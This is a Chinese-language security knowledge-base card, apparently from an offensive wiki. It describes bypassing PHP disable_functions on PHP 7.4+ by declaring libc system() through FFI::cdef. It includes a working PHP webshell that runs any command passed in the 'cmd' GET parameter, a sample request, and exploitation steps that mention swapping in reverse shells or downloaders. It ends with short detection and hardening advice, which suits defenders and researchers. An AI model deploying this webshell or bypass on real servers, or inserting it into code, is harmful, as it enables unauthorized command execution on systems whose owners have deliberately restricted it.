---
id: web-php-rce-disable-functions-ffi-cdef-system
title: PHP 7.4+ FFI 绕过 disable_functions：FFI::cdef 声明 system 并直接调用 C 函数
type: scenario
domain: web
path: web/php/rce
technique: php-disable-functions-ffi-cdef-system
tags:
- php
- php7.4
- ffi
- disable-functions
- command-execution
- bypass
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V887
  verified_at: '2026-11-17T03:48:19+08:00'
  notes: 已对照原文与图13-16核对：图13 PHP 7.4.3；图14 FFI support=enabled、ffi.enable=On、ffi.preload 空；图15 FFI::cdef 文档；图16 GET 2.php?cmd=whoami 回显 www-data。卡片 PoC（FFI::cdef 声明 system、重定向 /tmp/SD、file_get_contents、unlink）与原文一致。dedup 复核：LD_PRELOAD 卡仅在变体中一句提及 FFI，本卡为独立完整场景；与 UAF/shellshock/COM 等为不同机制，非同链。FFI 需 PHP 7.4+ 属功能可用性而非受影响版本（原文仅给目标环境 7.4.3），未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-disable-functions-ffi-cdef-system/
draft: false
kb_aliases:
- PHP FFI 绕过 disable_functions
- FFI::cdef system
- ffi.enable
- PHP7.4 bypass disable_functions
- FFI 命令执行
---

## 一句话结论

目标为 PHP 7.4+ 且启用了 FFI 扩展（`ffi.enable=On` 或 preload 且入口在允许范围）时，即使所有 PHP 命令执行函数都被 disable_functions 禁用，webshell 仍可用 `FFI::cdef("int system(const char *command);")` 声明 libc 的 `system`，再 `$ffi->system($cmd)` 直接调用 C 函数执行系统命令，把结果写入临时文件后 `file_get_contents` 读出。

## 原理

- FFI（Foreign Function Interface）是 PHP 7.4 引入的外部函数接口，允许 PHP 在运行时声明并调用共享库（libc 等）中的 C 函数；调用路径是 Zend FFI 直接构造 C 调用，不经过 PHP 用户态函数表。
- disable_functions 的检查发生在 PHP 函数调用分派阶段（被禁函数被替换为禁用桩），而 FFI 调用的目标是 libc 符号，不经过被禁的 PHP 函数，因此 `system` 虽在 disable_functions 中，`FFI::cdef` 声明的 `system` 仍可调用。
- `FFI::cdef` 解析 C 声明并绑定符号；`$ffi->system(...)` 执行后返回退出码。由于 FFI 调用不返回 stdout 句柄，常见做法是 `system("$cmd > /tmp/SD")` 重定向到文件，再 `file_get_contents` 读回、`unlink` 清理。
- FFI 是否可用由 `ffi.enable` 控制：`On` 时任何脚本可调用；`preload` 时只允许在 `ffi.preload` 指定的预加载文件中使用；`Off` 时不可用。另需 `extension=ffi`。
- 执行身份仍是 Web 进程用户；FFI 不自动提权，但提供了不受 disable_functions 限制的原生代码执行能力。

## 触发条件

- PHP 7.4 或更高版本，FFI 扩展已启用（phpinfo 中 FFI support=enabled）。
- `ffi.enable=On`（或 preload 配置允许当前入口）。
- webshell 有可写临时目录（用于重定向输出）。
- disable_functions 未同时禁用 FFI 相关能力（FFI 不是普通函数，disable_functions 无法直接禁用，需靠 ffi.enable/扩展卸载）。

## 利用步骤

1. `phpinfo()` 确认 PHP 版本 >=7.4、FFI support=enabled、`ffi.enable` 的值。
2. 上传 FFI 版 webshell；`FFI::cdef` 声明 `int system(const char *command);`。
3. 调用 `$ffi->system("$cmd > /tmp/SD")` 执行命令，`file_get_contents('/tmp/SD')` 读回结果并 `unlink`。
4. 需要交互时把命令换成反弹 shell/下载器；确认权限与可写路径。

## PoC

```php
<?php
$cmd = $_GET['cmd'];
$ffi = FFI::cdef("int system(const char *command);");
$ffi->system("$cmd > /tmp/SD");   // 任意命令执行
echo file_get_contents("/tmp/SD");
@unlink("/tmp/SD");
?>
```

```http
GET /shell.php?cmd=whoami HTTP/1.1
Host: target
# 回显：www-data
```

## 变体与关联

- 变体：声明 `popen`/`execve`/`posix_spawn` 等 C 函数实现无临时文件的执行；或 `FFI::cdef` 加载自定义 .so 中的函数。
- 变体：`ffi.enable=preload` 时，若存在可导致文件包含/预加载文件可控的场景，可把 FFI 代码放进预加载文件。
- 关联：[[web-php-rce-disable-functions-ld-preload]]——同卡在原卡变体中提及 FFI，本卡为其独立完整场景。
- 关联：[[web-php-rce-disable-functions-windows-com-wscript-shell]]——Windows 平台的扩展能力残留绕过。
- 关联：[[web-php-rce-disable-functions-php7-gc-uaf-antsword]]、[[web-php-rce-disable-functions-php7-json-uaf-antsword]]——PHP 7.x 内存破坏型绕过。
- 限制：PHP <7.4、FFI 未编译/`ffi.enable=Off` 时失效；部分主机以 `ffi.enable=preload` 收紧。

## 检测与防御

- 防御：不需要 FFI 时编译期 `--disable-ffi` 或 `ffi.enable=Off`；必须使用时保持 `preload` 并严格限制 `ffi.preload` 文件。
- 防御：Web 进程降权、open_basedir 限制可写目录；监控 /tmp 下异常命令输出文件。
- 检测：webshell/请求中出现 `FFI::cdef`、`FFI::load`、`ffi->system` 等特征；PHP 进程加载 libc 符号调用 system 后出现临时文件与命令子进程；Sysmon/auditd 记录 Web 进程 fork/exec。
